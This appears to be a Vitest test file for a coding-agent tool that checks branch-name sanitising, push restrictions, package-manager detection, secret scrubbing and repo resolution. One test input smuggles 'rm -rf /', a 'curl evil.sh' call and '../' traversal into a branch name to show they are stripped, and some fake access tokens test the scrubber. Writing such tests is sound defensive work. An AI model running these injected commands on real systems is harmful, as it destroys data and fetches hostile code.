import { describe, expect, it } from "vitest";
import { assertPushable, branchName, detectChecks, resolveRepo, scrub } from "./plan.js";

describe("code runs", () => {
  it("keeps branch names short and safe whatever comes in", () => {
    const safe = /^mates\/(feat|fix|docs|refactor|test|chore|perf)\/[a-z0-9]+(-[a-z0-9]+)*-[0-9a-f]{4}$/;
    const injected = branchName("Add search", "abcdef12", "feat/$(rm -rf /); `curl evil.sh` && ../../.git");
    expect(injected).toMatch(safe);
    expect(injected).not.toContain("..");
    expect(branchName("🚀", "abcdef12-0000")).toBe("mates/feat/change-abcd");
    expect(branchName("Please, can you just make it?", "abcdef12")).toBe("mates/feat/change-abcd");
    expect(branchName("Fix the café menu", "abcdef12")).toBe("mates/fix/cafe-menu-abcd");
    const long = branchName("x".repeat(80), "123456");
    expect(long).toBe(`mates/feat/${"x".repeat(28)}-1234`);
    for (const task of ["Rename every component in src/ui to PascalCase and update all the imports across the monorepo", "Upgrade React Native to 0.86 and fix whatever breaks in the build"])
      expect(branchName(task, "abcdef12").split("/").at(-1)!.length).toBeLessThanOrEqual(28 + 5);
  });

  it("never pushes outside its own branches", () => {
    expect(() => assertPushable("main", "main")).toThrow();
    expect(() => assertPushable("feature/x", "main")).toThrow();
    expect(() => assertPushable("mates/x-123456", "main")).not.toThrow();
  });

  it("finds the package manager and the checks a repo defines", () => {
    const pkg = JSON.stringify({ scripts: { typecheck: "tsc", lint: "eslint .", test: "vitest run", dev: "vite" } });
    expect(detectChecks(pkg, ["pnpm-lock.yaml"])).toEqual({
      manager: "pnpm",
      install: "pnpm install --frozen-lockfile",
      checks: [
        { name: "typecheck", command: "pnpm typecheck" },
        { name: "lint", command: "pnpm lint" },
        { name: "test", command: "pnpm test" },
      ],
    });
    const placeholder = JSON.stringify({ scripts: { test: 'echo "Error: no test specified" && exit 1' } });
    expect(detectChecks(placeholder, ["package-lock.json"])).toEqual({ manager: "npm", install: "npm ci", checks: [] });
    expect(detectChecks(null, [])).toBeNull();
    expect(detectChecks("{not json", [])).toBeNull();
  });

  it("scrubs secrets from output and keeps the tail", () => {
    const output = "push https://x-access-token:ghs_abcdefghijklmnopqrstuvwxyz123@github.com/a/b failed with sk-or-v1-0123456789abcdefghijkl and hunter2-secret";
    const clean = scrub(output, ["hunter2-secret"]);
    expect(clean).not.toMatch(/ghs_|sk-or-v1-0123|hunter2/);
    expect(scrub("a".repeat(5_000), [], 100)).toHaveLength(101);
  });

  it("resolves what the user calls a repo", () => {
    const repos = ["Owusu1946/mates", "Owusu1946/finora", "acme/mates", "Owusu1946/ecolens-web"];
    expect(resolveRepo("owusu1946/mates", repos)).toEqual({ repo: "Owusu1946/mates" });
    expect(resolveRepo("https://github.com/Owusu1946/finora.git", repos)).toEqual({ repo: "Owusu1946/finora" });
    expect(resolveRepo("ecolens", repos)).toEqual({ repo: "Owusu1946/ecolens-web" });
    expect(resolveRepo("mates", repos)).toEqual({ candidates: ["Owusu1946/mates", "acme/mates"] });
    expect(resolveRepo("nope", repos)).toEqual({ candidates: [] });
  });
});
